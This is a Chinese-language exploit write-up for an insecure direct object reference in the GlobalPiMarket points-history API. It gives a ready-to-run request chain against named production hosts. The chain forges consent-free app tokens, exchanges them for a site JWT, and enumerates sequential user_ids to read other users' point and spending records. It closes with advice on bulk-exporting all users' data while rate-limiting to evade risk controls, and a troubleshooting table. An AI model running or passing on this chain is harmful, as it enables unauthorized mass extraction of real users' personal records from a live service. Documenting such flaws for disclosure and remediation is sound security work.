# GPM / GlobalPiMarket 积分账本 IDOR

## 结论

`GET https://apimainnet.globalpimarket.com/points/history/{user_id}?page=N`
只校验「请求是否携带有效登录态」，**不校验路径中的 `user_id` 是否属于当前会话**。
任意 GPM 普通用户（role=User）可枚举自增 `user_id`，读取全部其他用户的积分收支流水：

- `user_id`、`type`（Earned/Spent）、`amount`
- `description`（如 `Rewarded ad`、`Pi NOW activation for product: ...`）
- `created_at`、`expense_type_id`、`expense_type_name`

属水平越权（IDOR），可批量导出该 App 全量用户消费与积分行为记录。严重度受限于数据面为积分/行为记录，不含资金凭证，故 medium。

## 前置条件

1. 一个 `scope=full_access` 的自建 Pi 账号 Bearer。
   - 本目标可用 `POST https://api.minepi.com/api/users/apple` 的 Apple identity token 未验签（alg=none）缺陷零成本自建，见同任务其它条目。
2. 该账号对 `app_slug=pgm-piglobalmarket` 调
   `POST https://socialchain.app/api/apps/consent_sharing`，自签 app-scoped 令牌
   （`scopes` 可自选 `username` / `payments` / `wallet_address`，**无需真实用户同意记录**）。
3. 该 app 令牌被 `api.minepi.com/v2/me` 采信并回出 app-specific uid。
4. 用该令牌向 GPM 后端 `POST /users/v2/login` 换取 GPM 自有 JWT（`role=User`）。

## 请求链（照着跑）

### 0) 自签 app-scoped 令牌

```http
POST https://socialchain.app/api/apps/consent_sharing
Authorization: Bearer <自建 full_access Bearer>
Content-Type: application/json

{"app_slug":"pgm-piglobalmarket","scopes":["username","payments","wallet_address"]}
```

预期 200，返回 `oauth.access_token`（app 令牌）与 `app.slug=pgm-piglobalmarket`、`app.frontend_url=https://globalpimarket.com`。

### 1) 换 GPM 自有 JWT

```http
POST https://apimainnet.globalpimarket.com/users/v2/login
Content-Type: application/json

{"accessToken":"<app 令牌>","user":{"uid":"<pi uid>","username":null}}
```

预期 200：

```json
{"status":"ok","token":"<GPM JWT>","userInfo":{"id":267065,"role":"User","uid":"<pi uid>"}}
```

### 2) 阳性基线（本人账本，确认 JWT 有效）

```http
GET https://apimainnet.globalpimarket.com/users/user/wallet
Authorization: Bearer <GPM JWT>
```

预期 200，`points.history` 中所有 `user_id` = 本人 id（例如仅一条 `Daily login / +50`）。
注意：该接口始终按 token 归属返回，**不能用它证明越权**。

### 3) 越权读取他人账本（核心判定）

```http
GET https://apimainnet.globalpimarket.com/points/history/1?page=1
Authorization: Bearer <GPM JWT>
```

预期 200：

```json
{"status":"ok","history":[
  {"id":3864698,"user_id":1,"type":"Earned","amount":50,"description":"Rewarded ad","created_at":"..."},
  {"id":3864690,"user_id":1,"type":"Spent","amount":100,"description":"Pi NOW activation for product: ...","expense_type_id":7,"expense_type_name":"Pi NOW activation"}
]}
```

`history[].user_id` 全部为路径中的他人 id，且是真实流水 → IDOR 成立。
同法测 `GET /points/history/267064?page=1` 亦返回该用户真实记录。

### 4) 阴性对照（证明有登录校验，避免误报成「完全未授权」）

```http
GET https://apimainnet.globalpimarket.com/points/history/1?page=1
（无 Authorization）
→ 401 {"status":"error","message":"Authentication required"}

（Authorization: Bearer garbage）
→ 401 {"status":"error","message":"Invalid token"}
```

## 批量导出

`user_id` 为自增整数，顺序枚举并翻 `page` 即可导出全量用户积分/消费行为。
建议限速（>=0.3s/请求），避免触发风控；非法或不存在 id 返回空 history，可据空/非空区分有效 id。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 直接拿 Pi Bearer 打 GPM 接口 401 | 必须先走 `/users/v2/login` 换成 GPM 自有 JWT |
| consent_sharing 拿不到 app 令牌 | `app_slug` 拼错或 scopes 不含所需范围 |
| 测 `/users/user/wallet` 以为安全 | 该接口恒按 token 归属返回，需改用 `/points/history/{user_id}` |
| 见到 401 就判不可用 | 那是无令牌对照；按步骤 0-1 取到 JWT 后再测 |
| 越权返回空数组 | user_id 不存在，换相邻 id 或先验证本人 id 附近区间 |
